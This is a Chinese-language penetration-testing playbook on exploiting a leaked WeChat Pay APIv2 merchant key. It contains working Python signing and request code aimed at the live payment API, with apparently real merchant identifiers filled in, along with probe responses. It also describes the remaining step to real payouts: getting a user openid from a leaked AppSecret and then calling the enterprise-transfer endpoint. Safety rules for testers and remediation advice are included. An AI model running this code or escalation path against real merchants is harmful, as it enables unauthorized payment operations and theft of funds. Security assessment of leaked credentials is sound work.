# 微信支付 v2 商户密钥泄露：权限门定位到「签名已过 / mTLS 另论」

> 用途：当目标侧（源码、配置、前端产物、数据库、日志）泄露了微信支付商户
> `appid` + `mch_id` + APIv2 密钥时，如何在**不造成真实资金损失**的前提下，
> 把能力边界精确卡到「签名门已过、到底到了哪一层」，而不是笼统写“可退款”。

## 0. 前置条件与纪律
- 需要：`appid`、`mch_id`、**APIv2 密钥（32 位）**。本次实例（已脱敏，仅作字段示例）：
  - `appid = wxe40d9335eed96170`
  - `mch_id = 1530018631`
  - `APIv2KEY = <REDACTED_WECHATPAY_V2_KEY>`
- 执行机可直连 `api.mch.weixin.qq.com:443`。
- **纪律（必须遵守）**：
  - 查单/关单只用**刻意不存在的订单号**（如 `QA<随机>NOPE<随机>`）；
  - 企业付款只用**明显非法的 openid**（如 `oQA<随机>INVALID`）+ `amount=1`；
  - **绝不**提交真实订单号、有效 openid、有效收款人；一旦三者齐备即可能真实出款；
  - 串行 ≥3s/发，避免触发风控。

## 1. v2 签名（MD5）
规则：取所有**非空**参数（不含 `sign`），按参数名 **ASCII 升序** 拼成 `k=v&k=v...`，
末尾追加 `&key=<APIv2KEY>`，`MD5(...)` 后 **转大写**。

```python
import hashlib, random, string, time
import xml.etree.ElementTree as ET
import requests

API = "https://api.mch.weixin.qq.com"
APPID = "wxe40d9335eed96170"          # 泄露值
MCHID = "1530018631"                   # 泄露值（转账接口字段名是 mchid）
KEY   = "<REDACTED_WECHATPAY_V2_KEY>"  # APIv2 密钥

sess = requests.Session()
sess.trust_env = False                 # 关键：别让系统/平台代理改写 TLS

def rnd(n=8):
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=n))

def sign(d, key=KEY):
    s = "&".join(f"{k}={d[k]}" for k in sorted(d) if d[k] != "" and k != "sign")
    return hashlib.md5((s + "&key=" + key).encode("utf-8")).hexdigest().upper()

def to_xml(d):
    return "<xml>" + "".join(f"<{k}>{v}</{k}>" for k, v in d.items()) + "</xml>"

def post(path, d, cert=None, timeout=20):
    d["sign"] = sign(d)
    body = to_xml(d).encode("utf-8")
    r = sess.post(API + path, data=body,
                  headers={"Content-Type": "text/xml"}, timeout=timeout,
                  cert=cert, verify=True)
    try:
        root = ET.fromstring(r.content)
        flat = {c.tag: (c.text or "") for c in root}
    except Exception:
        flat = {"_raw": r.text[:300]}
    return r.status_code, flat
```

## 2. 四发探针与判据

### 2.1 查单（证明密钥有效、签名被接受）
```python
d = {"appid": APPID, "mch_id": MCHID,
     "out_trade_no": "QA" + rnd() + "NOPE" + rnd(),
     "nonce_str": rnd(32)}
print(post("/pay/orderquery", d))
# 200 {'return_code':'SUCCESS','return_msg':'OK','result_code':'FAIL',
#      'err_code':'ORDERNOTEXIST','err_code_des':'订单不存在'}
```

### 2.2 关单（幂等，无副作用）
```python
d = {"appid": APPID, "mch_id": MCHID,
     "out_trade_no": "QA" + rnd() + "NOPE" + rnd(), "nonce_str": rnd(32)}
print(post("/pay/closeorder", d))
# 200 return_code=SUCCESS / result_code=SUCCESS（对不存在单幂等成功）
```

### 2.3 退款（阴性对照：必须双向 TLS 客户端证书）
```python
d = {"appid": APPID, "mch_id": MCHID, "nonce_str": rnd(32),
     "out_trade_no": "QA" + rnd() + "NOPE" + rnd(),
     "out_refund_no": "QA" + rnd() + "NOPE" + rnd(),
     "total_fee": "1", "refund_fee": "1"}
print(post("/secapi/pay/refund", d))      # 不传 cert=
# HTTP 400 <html>...<title>400 No required SSL certificate was sent</title>...nginx
# ⇒ 仅持有 v2 密钥不足以退款；退款要求 apiclient_cert.pem/apiclient_key.pem
```

### 2.4 企业付款到零钱（核心正结论：无客户端证书即达业务层）
```python
d = {  # 注意：该接口字段是 mch_appid / mchid，不是 appid / mch_id
    "mch_appid": APPID,
    "mchid": MCHID,
    "nonce_str": rnd(32),
    "partner_trade_no": "QA" + rnd() + "TR" + rnd(),
    "openid": "oQA" + rnd() + "INVALID",   # 刻意非法，不构成真实收款人
    "check_name": "NO_CHECK",
    "amount": "1",                          # 整数分
    "desc": "qa",
}
print(post("/mmpaymkttransfers/promotion/transfers", d))
# 200 {'return_code':'SUCCESS','return_msg':'参数错误:openid字段不正确',
#      'result_code':'FAIL','err_code':'PARAM_ERROR',
#      'err_code_des':'参数错误:openid输入有误'}
# 换第二个非法 openid 复现同一回执 ⇒ 签名门已过，业务层校验 openid
```

## 3. 判据表
| 探针 | 观测 | 结论 |
|---|---|---|
| `/pay/orderquery` 不存在单 | `ORDERNOTEXIST` | 密钥/商户在线，**签名通过** |
| `/pay/closeorder` 不存在单 | `SUCCESS/SUCCESS` | 关单接口可调用（幂等） |
| `/secapi/pay/refund` 无证书 | `400 No required SSL certificate was sent` | 退款卡 **mTLS**，v2 key 不够 |
| `/mmpaymkttransfers/promotion/transfers` 无证书 + 非法 openid | `SUCCESS` + `PARAM_ERROR:openid输入有误` | **签名门已过，达 openid 业务层** |
| 任一接口，key 改 32 个 0 | `SIGNERROR` | 对照：服务端确实验签 |

## 4. 能力边界（写成报告时要这么写）
- **已证**：凭据有效；以该商户身份可查单、关单；企业付款接口在不具备客户端证书时被受理并进入业务校验；
  故该商户的「企业付款到零钱」产品极可能已开通（依据：未回 `NOAUTH`/`产品未开通`，属推断，非直接观测）。
- **未证 / 不成立**：仅凭 v2 密钥**不能退款**（mTLS 拦截）；未提交有效 openid，**未发生任何真实转账**。
- **真实资金风险的唯一剩余门槛**：一个属于该 `mch_appid` 的真实用户 openid。
  若同批泄露物里还有该 appid 的 `AppSecret`（或小程序/公众号登录态），
  即可用 `code2session`/网页授权换取 openid（**此延伸路径本条未实测，勿当已验证结论写**）——
  一旦拿到 openid，`transfers` 即可按 `amount` 出款，构成真实资金损失。

## 5. 常见失败/误判
- `SIGNERROR`：签名串含空值或 `sign` 自身、未 ASCII 升序、MD5 未大写、误用 APIv3 密钥/平台证书。
- `transfers` 字段名写错（`appid`/`mch_id`）→ `SIGNERROR` 或 `PARAM_ERROR`。
- `amount="1.00"` 或浮点 → `PARAM_ERROR`（必须整数分）。
- 走系统/mitm 代理 → TLS 改写、假 400/502：`--noproxy '*'` / `trust_env=False`。
- 把 `ORDERNOTEXIST`、`PARAM_ERROR:openid输入有误` 当成“无权限/无效凭据”是最大误判：
  二者都是**业务层**回执，恰好说明权限门已过。
- 把 `400 No required SSL certificate` 当成“接口废弃/目标不可达”同样是误判：它是 mTLS 层拒绝。

## 6. 修复建议
- 立即在商户平台**重置 APIv2 密钥**（重置即令旧 key 全部失效），并排查泄露源头
  （源码仓、CI 变量、配置文件、前端 bundle、日志、数据库备份）。
- 若确需保留企业付款/退款能力，改为 **APIv3 + 商户平台证书**，并对出款接口加二次审批/IP 白名单。
- 核对商户平台「资金流水 / API 调用日志」，排查异常的 orderquery / closeorder / transfers 调用。
- 企业付款到零钱属高风险产品：未开展业务则直接申请关闭该产品权限。
